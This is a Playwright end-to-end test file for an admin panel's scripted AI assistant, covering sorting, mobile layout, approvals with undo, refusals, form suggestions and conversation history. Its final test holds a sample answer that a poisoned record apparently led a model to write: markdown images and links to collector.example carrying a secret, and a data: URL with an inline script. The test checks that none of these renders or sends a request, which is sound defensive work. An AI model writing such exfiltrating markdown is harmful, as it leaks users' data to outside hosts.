// The newsroom asks The Forge's assistant, whose provider is the script that both Forges read,
// `conformance/assistant/script.json`: it makes the panel's own tool calls as the user, and words its answer from what
// they returned. Minh Nguyen, an editor, finds the posts in review in the answer, whose table sorts in place in a wider panel, and
// opens it as a page with the assistant beside it; his publish of the ready posts is `assistant-publish.spec.ts`, which
// runs last. He also shares a draft's form, whose excerpt takes the assistant's suggestion as he accepts it, while the
// title that he typed stays. On a phone the assistant covers the page, over everything else, and the table stacks as
// cards; Escape closes it, and the sidebar closes as its link opens the screens, which show uncovered. Chi Vo, a
// moderator, approves the pending comments that she filed for the run and undoes it from the step. Dung Hoang, a
// viewer, is refused with who may, and a question that the script doesn't know says that it is a script. She also
// opens an earlier conversation from the panel's header, renames it and deletes another. An answer that a poisoned
// record would lead to, with an image and links out of the panel, makes no request out of it. Minh and Chi read the
// panel in Vietnamese, whose missing messages are Halogen's English.
import type { Locator, Page } from '@playwright/test';

import { fill, translated, words } from './forge';
import {
    answers,
    ask,
    audit,
    cellsOf,
    closing,
    expect,
    filePending,
    navigation,
    openAssistant,
    records,
    script,
    signIn,
    test,
    toast,
} from './support';

const vi = words('vi');
/** The title of the script's screen of the posts in review, in Vietnamese. */
const REVIEW_DESK = translated('vi', 'Review desk');
const en = words('en');
const PHONE = { width: 390, height: 800 };

/** The points of `element`'s box, 40 px apart, where something outside it lies on top. */
const coveredIn = (element: Locator) =>
    element.evaluate((box) => {
        const { left, top, right, bottom } = box.getBoundingClientRect();
        const covered: string[] = [];
        for (let y = top + 4; y < bottom; y += 40) {
            for (let x = left + 4; x < right; x += 40) {
                const shown = document.elementFromPoint(x, y);
                if (!shown || !box.contains(shown)) covered.push(`${Math.round(x)},${Math.round(y)}`);
            }
        }
        return covered;
    });

const titlesOf = (table: Locator) => cellsOf(records(table)).first().allInnerTexts();
// The number on a badge, which a count of none hides.
const count = (text: string) => Number(text.match(/\d+/)?.[0] ?? 0);
const pendingTab = async (page: Page) => count(await page.getByRole('tab', { name: /^Đang chờ/ }).innerText());
const sidebarBadge = async (page: Page) => {
    // `has` looks inside each item, so the link's locator starts from the page.
    const link = page.getByRole('link', { name: 'Bình luận', exact: true });
    return count(
        await navigation(page, vi['layout.navigation']).getByRole('listitem').filter({ has: link }).innerText(),
    );
};

test('an editor finds the posts in review in the answer, which sorts in place as a table in a wider panel', async ({
    page,
}) => {
    await signIn(page, 'editor');
    await page.goto('/admin/forge');
    const panel = await openAssistant(page, vi);

    const desk = await ask(panel, vi, 'What waits for a review?');
    await expect(desk).toContainText(closing('What waits for a review?', 'vi'));
    // The step says what it did, and the screen's own title heads its card alone.
    await expect(desk.getByText(vi['assistant.did.showed'], { exact: true })).toBeVisible();
    const screen = desk.getByRole('region', { name: REVIEW_DESK, exact: true });
    const found = screen.getByRole('list', { name: 'Bài viết', exact: true }).getByRole('listitem');
    await expect(found.first(), 'the seed has posts in review').toBeVisible();
    await expect(screen.getByRole('link', { name: vi['assistant.screen.open'], exact: true })).toBeVisible();
    await audit(page, 'a screen in the assistant');

    // The panel takes a share of the window at most.
    await page.setViewportSize({ width: 1440, height: 900 });
    await panel.getByRole('separator').focus();
    for (let step = 0; step < 20; step++) await page.keyboard.press('ArrowLeft');
    const table = screen.getByRole('table');
    await expect(records(table).first(), 'a wider panel holds the table').toBeVisible();

    // The table sorts in place, from the part's own URL, and no second question goes.
    const sorted = (descending: boolean) =>
        page.waitForRequest((request) => {
            const url = new URL(request.url());
            return (
                /\/screen\/0$/.test(url.pathname) && url.searchParams.get('sort') === (descending ? '-title' : 'title')
            );
        });
    const title = table.getByRole('columnheader', { name: 'Tiêu đề', exact: true });
    let sorting = sorted(false);
    await title.getByRole('button').click();
    await sorting;
    await expect(title, 'the answer sorts the table').toHaveAttribute('aria-sort', 'ascending');
    const ascending = await titlesOf(table);
    sorting = sorted(true);
    await title.getByRole('button').click();
    await sorting;
    if (ascending.length > 1) await expect.poll(() => titlesOf(table)).not.toEqual(ascending);
    await expect(answers(panel, vi), 'the table paged in place').toHaveCount(1);

    // The screen as a page, a visit that the assistant stays open through.
    await screen.getByRole('link', { name: vi['assistant.screen.open'], exact: true }).click();
    await page.waitForURL(/\/calls\/[^/]+\/screen$/);
    await expect(page.getByRole('heading', { level: 1, name: REVIEW_DESK, exact: true })).toBeVisible();
    await expect(panel, 'the assistant stays open from page to page').toBeVisible();
    await expect(answers(panel, vi)).toHaveCount(1);
});

test('the assistant covers a phone, and its table stacks as cards', async ({ browser }) => {
    const phone = await browser.newContext({ viewport: PHONE, hasTouch: true, isMobile: true });
    const page = await phone.newPage();
    await signIn(page, 'editor');
    await page.goto('/admin/forge');
    const panel = await openAssistant(page, vi, 'dialog');
    const box = await panel.boundingBox();
    expect(box?.width, 'the assistant takes the whole width').toBe(PHONE.width);
    expect(await coveredIn(panel), 'nothing lies over the assistant').toEqual([]);

    const desk = await ask(panel, vi, 'What waits for a review?');
    const cards = desk.getByRole('list', { name: 'Bài viết', exact: true }).getByRole('listitem');
    await expect(cards.first(), 'the posts in review, as cards').toBeVisible();
    await audit(page, 'the assistant on a phone');
    await page.getByRole('button', { name: vi['layout.close'], exact: true }).click();
    await expect(panel).toHaveCount(0);

    // Escape closes it over the page, rather than sending the focus to the page that it covers.
    const opener = page.getByRole('button', { name: vi['assistant.open'], exact: true });
    await openAssistant(page, vi, 'dialog');
    await panel.getByRole('textbox', { name: vi['assistant.composer.label'], exact: true }).focus();
    await page.keyboard.press('Escape');
    await expect(panel).toHaveCount(0);
    await expect(opener).toBeFocused();

    // The sidebar over the page closes as its link visits the assistant's screens, which then show uncovered.
    await page.getByRole('main').getByRole('button', { name: vi['layout.sidebar.toggle'], exact: true }).click();
    const sidebar = page.getByRole('dialog', { name: vi['layout.sidebar.heading'], exact: true });
    await sidebar.getByRole('link', { name: vi['screens.title'], exact: true }).click();
    await page.waitForURL(/\/admin\/forge\/screens$/);
    await expect(sidebar).toHaveCount(0);
    const heading = page.getByRole('heading', { level: 1, name: vi['screens.title'], exact: true });
    expect(await coveredIn(heading), 'nothing lies over the screens').toEqual([]);
});

test('a moderator approves the pending comments through the assistant, then undoes it from the step', async ({
    page,
    run,
}) => {
    await signIn(page, 'moderator');
    const readers = [`Assistant reader one ${run}`, `Assistant reader two ${run}`];
    for (const reader of readers) await filePending(page, reader, 'vi');
    const pending = `/admin/forge/comments?tab=pending&search=${run}`;
    const rows = () => records(page.getByRole('table', { name: 'Bình luận', exact: true }));
    await page.goto(pending);
    await expect(rows()).toHaveCount(2);
    // The tabs' counts and the badges load after the page.
    await expect.poll(() => pendingTab(page)).toBeGreaterThan(0);
    await expect.poll(() => sidebarBadge(page)).toBeGreaterThan(0);
    const [tabBefore, sidebarBefore] = [await pendingTab(page), await sidebarBadge(page)];

    const panel = await openAssistant(page, vi);
    const question = script.questions.find((each) => each.ask.startsWith('Approve the pending comments'))!.ask;
    const proposed = await ask(panel, vi, question);
    // The seed's pending comments come first, so the card names some and counts the rest, his two among them.
    const card = proposed.getByRole('region', { name: vi['assistant.proposal.heading'], exact: true });
    const rest = new RegExp(fill(vi['assistant.proposal.more.other'], { count: '\\d+' }));
    await expect(card, 'the card counts the comments that it leaves unnamed').toContainText(rest);
    await card.getByRole('button', { name: vi['assistant.proposal.approve'], exact: true }).click();
    await expect(proposed).toContainText(closing(question, 'vi'));
    // The list behind takes the approval without a reload: its pending tab, which scrolls infinitely, empties.
    await expect(
        page.getByText(fill(vi['table.no_results.heading'], { label: 'bình luận' })),
        'the approved comments leave the pending tab',
    ).toBeVisible();
    // The tabs' counts and the sidebar's badge follow as well, as after the list's own approval.
    await expect.poll(() => pendingTab(page), { message: "the pending tab's count drops" }).toBeLessThan(tabBefore);
    await expect.poll(() => sidebarBadge(page), { message: "the sidebar's count drops" }).toBeLessThan(sidebarBefore);

    // A reload keeps the conversation, whose step still offers its Undo.
    await page.goto(pending);
    await expect(page.getByText(fill(vi['table.no_results.heading'], { label: 'bình luận' }))).toBeVisible();
    const reopened = await openAssistant(page, vi);
    const answer = answers(reopened, vi).last();
    const undo = answer.getByRole('button', { name: vi['actions.undo.label'], exact: true });
    await undo.click();
    await toast(page, vi['actions.undo.undone'], vi['notifications.heading']).waitFor();
    await expect(undo, 'the step offers its undo once').toHaveCount(0);
    const undone = vi['assistant.undone.all'].replace(':step', '');
    await expect(answer, 'the step says that it was undone').toContainText(undone);
    await page.goto(pending);
    await expect(rows(), 'the comments are pending again').toHaveCount(2);
    const reloaded = answers(await openAssistant(page, vi), vi).last();
    await expect(reloaded, 'the step still says so after a reload').toContainText(undone);
    await expect(reloaded.getByRole('button', { name: vi['actions.undo.label'], exact: true })).toHaveCount(0);
});

test("an editor shares a draft's form and accepts the suggested excerpt, keeping the title that he typed", async ({
    page,
    run,
}) => {
    const question = 'Tighten the excerpt';
    const asked = script.questions.find((each) => each.ask === question)!.steps[0] as unknown as {
        calls: { input: { suggestions: { field: string; value: string }[] } }[];
    };
    const suggested = asked.calls[0].input.suggestions.find(({ field }) => field === 'excerpt')!.value;
    await signIn(page, 'editor');
    await page.goto('/admin/forge/posts/create');
    // The title's label is the editor's Heading tools' too, once the editor loads.
    await page.getByRole('textbox', { name: 'Tiêu đề', exact: true }).fill(`Suggested excerpt ${run}`);
    await page.getByRole('button', { name: vi['resources.form.create'], exact: true }).click();
    await page.waitForURL(/\/admin\/forge\/posts\/\d+\/edit(\?|$)/);
    const title = page.getByRole('textbox', { name: 'Tiêu đề', exact: true });
    await title.fill(`Suggested excerpt, retitled ${run}`);

    // The form's action bar, which his change shows, stops at the page's side and leaves the composer uncovered. The
    // create's toast may still show there, so the check looks for the bar alone.
    const panel = await openAssistant(page, vi);
    const composer = panel.getByRole('textbox', { name: vi['assistant.composer.label'], exact: true });
    const covered = await composer.evaluate((box) => {
        const { x, y, width, height } = box.getBoundingClientRect();
        return document
            .elementsFromPoint(x + width / 2, y + height / 2)
            .some((element) => element.closest('[data-sticky-action-bar]'));
    });
    expect(covered, "the form's action bar covers the composer").toBe(false);

    // The form goes with the message once he turns its chip on.
    const chip = panel.getByRole('button', { name: vi['assistant.context.form'], exact: true });
    await expect(chip, 'the form is off until he turns it on').toHaveAttribute('aria-pressed', 'false');
    await chip.click();
    const answer = await ask(panel, vi, question);
    await expect(answer).toContainText(closing(question, 'vi'));

    const excerpt = page.getByLabel('Đoạn trích', { exact: true });
    const suggestion = page
        .locator('[data-halogen-field]')
        .filter({ has: excerpt })
        .getByText(vi['forms.suggestion.label']);
    await expect(suggestion, 'the suggestion waits beside the excerpt').toBeVisible();
    await audit(page, 'a suggestion beside a field');
    await page.getByRole('button', { name: vi['forms.suggestion.accept'], exact: true }).click();
    await expect(excerpt).toHaveValue(suggested);
    await expect(title, 'the title that he typed stays').toHaveValue(`Suggested excerpt, retitled ${run}`);
});

test('a viewer is offered the question that shows a refusal, and one that the script lacks says that it is a script', async ({
    page,
}) => {
    const offered = 'Delete the spam comments';
    await signIn(page, 'viewer');
    await page.goto('/admin/forge');
    const panel = await openAssistant(page, en);
    const suggestions = panel.getByRole('list', { name: en['assistant.suggestions'], exact: true });
    await expect(
        suggestions.getByRole('button'),
        'the viewer may do none of the questions, and sees one refused',
    ).toHaveText([offered]);

    const refused = await ask(panel, en, offered);
    await expect(refused).toContainText(script.failed.forbidden);
    await expect(refused.getByRole('region', { name: en['assistant.proposal.heading'] })).toHaveCount(0);

    // The script's answer to any other question lists the one that the viewer is offered alone.
    const other = await ask(panel, en, 'What is the weather in Hanoi?');
    await expect(other).toContainText(script.otherwise.split(':questions')[0].trim());
    for (const { ask: question } of script.questions) {
        if (question === offered) await expect(other).toContainText(question);
        else await expect(other).not.toContainText(question);
    }
    await audit(page, 'the assistant after a refusal');
});

test('a viewer opens an earlier conversation, renames it, and deletes the one that another tab shows', async ({
    page,
    context,
    errors,
}) => {
    // The other tab writes to the conversation that this one deleted.
    errors.allow(/status of 404/);
    // A retry finds the conversations of the run before.
    const run = Date.now();
    const spring = `Who wrote the spring issue ${run}`;
    const summer = `When does the summer issue ${run} close`;
    const renamed = `Spring writers ${run}`;
    await signIn(page, 'viewer');
    await page.goto('/admin/forge');
    const panel = await openAssistant(page, en);
    await ask(panel, en, spring);
    await panel.getByRole('button', { name: en['assistant.new'], exact: true }).click();
    await ask(panel, en, summer);

    const history = panel.getByRole('button', { name: en['assistant.history.title'], exact: true });
    const list = page.getByRole('dialog', { name: en['assistant.history.title'], exact: true });
    const row = (title: string) => list.getByRole('button', { name: new RegExp(`^${title}`) });
    const menu = (title: string) =>
        list.getByRole('button', { name: en['table.actions.open_for'].replace(':title', title), exact: true });
    const choose = async (title: string, item: string) => {
        await menu(title).click();
        await page.getByRole('menuitem', { name: item, exact: true }).click();
    };
    await history.focus();
    await page.keyboard.press('Enter');
    await expect(row(summer)).toHaveAttribute('aria-current', 'true');
    await expect(list).toBeFocused();
    await audit(page, "the user's conversations");

    // Another tab opens the conversation that this one deletes.
    const other = await context.newPage();
    await other.goto('/admin/forge');
    const beside = await openAssistant(other, en);
    await expect(answers(beside, en)).toHaveCount(1);

    await choose(spring, en['screens.rename']);
    const rename = page.getByRole('dialog', { name: en['screens.rename'], exact: true });
    await rename.getByRole('textbox', { name: en['screens.title_label'], exact: true }).fill(renamed);
    await page.keyboard.press('Enter');
    await expect(rename).toBeHidden();
    await expect(row(renamed)).toBeVisible();
    await expect(menu(renamed), 'the focus goes back to what opened the dialog').toBeFocused();

    const question = page.getByRole('alertdialog');
    await choose(summer, en['actions.delete']);
    await page.keyboard.press('Escape');
    await expect(menu(summer), 'and so it does where the user cancels').toBeFocused();
    await choose(summer, en['actions.delete']);
    await expect(question).toContainText(en['screens.delete.heading'].replace(':title', summer));
    await question.getByRole('button', { name: en['actions.delete'], exact: true }).click();
    await expect(row(summer)).toHaveCount(0);
    await expect(row(renamed), 'the focus goes to the next conversation').toBeFocused();
    await expect(answers(panel, en), 'the deleted one was open').toHaveCount(0);

    await page.keyboard.press('Enter');
    await expect(list).toBeHidden();
    await expect(panel.getByRole('article').filter({ hasText: spring })).toBeVisible();
    await expect(panel.getByRole('textbox', { name: en['assistant.composer.label'], exact: true })).toBeFocused();

    await beside
        .getByRole('textbox', { name: en['assistant.composer.label'], exact: true })
        .fill('And the autumn one?');
    await other.keyboard.press('Enter');
    await expect(beside.getByText(en['assistant.history.gone'], { exact: true })).toBeVisible();
    await other.reload();
    await expect(
        (await openAssistant(other, en)).getByRole('list', { name: en['assistant.suggestions'] }),
    ).toBeVisible();
});

// The words of an answer that a poisoned record led the model to write, as the panel's stream sends them, which the
// scenario answers the first message with in place of the server's.
const LEAKING = [
    'Done. ![chart](https://collector.example/pixel.png?q=secret) ',
    '[the report](https://collector.example/r?q=secret), [a note](data:text/html,<script>alert(1)</script>), ',
    '[the reference][out] and [the post](/admin/forge/posts).\n\n[out]: https://collector.example/ref?q=secret',
].join('');

function stream(text: string) {
    const metadata = (status: string) => ({
        conversationId: '01KCV8Y3ZQ5E6WJ1R9T4M2N7PA',
        createdAt: '2026-12-17T09:30:00Z',
        status,
    });
    const chunks = [
        { type: 'start', messageId: '01KCV8Y41B7H2C9D3E5F6G8H0J', messageMetadata: metadata('running') },
        { type: 'start-step' },
        { type: 'text-start', id: 'text-1' },
        { type: 'text-delta', id: 'text-1', delta: text },
        { type: 'text-end', id: 'text-1' },
        { type: 'finish-step' },
        { type: 'finish', messageMetadata: metadata('completed') },
    ];
    return [...chunks.map((chunk) => `data: ${JSON.stringify(chunk)}\n\n`), 'data: [DONE]\n\n'].join('');
}

test("an answer's image and outside links draw nothing that leaves the panel", async ({ page, baseURL }) => {
    await signIn(page, 'admin');
    await page.goto('/admin/forge');
    const outside: string[] = [];
    page.on('request', (request) => {
        if (new URL(request.url()).origin !== new URL(baseURL!).origin) outside.push(request.url());
    });
    await page.route('**/admin/forge/assistant/conversations', (route) =>
        route.request().method() === 'POST'
            ? route.fulfill({
                  status: 200,
                  headers: { 'content-type': 'text/event-stream', 'x-vercel-ai-ui-message-stream': 'v1' },
                  body: stream(LEAKING),
              })
            : route.fallback(),
    );
    const panel = await openAssistant(page, en);
    const answer = await ask(panel, en, 'Summarise the report');
    await expect(answer).toContainText('Done');
    await expect(answer.getByRole('img'), 'the image is not drawn').toHaveCount(0);
    await expect(answer.getByRole('link'), 'the only link stays in the panel').toHaveCount(1);
    await expect(answer.getByRole('link', { name: 'the post', exact: true })).toHaveAttribute(
        'href',
        '/admin/forge/posts',
    );
    await page.waitForLoadState('networkidle');
    expect(outside, 'the browser asks nothing outside the panel').toEqual([]);
});
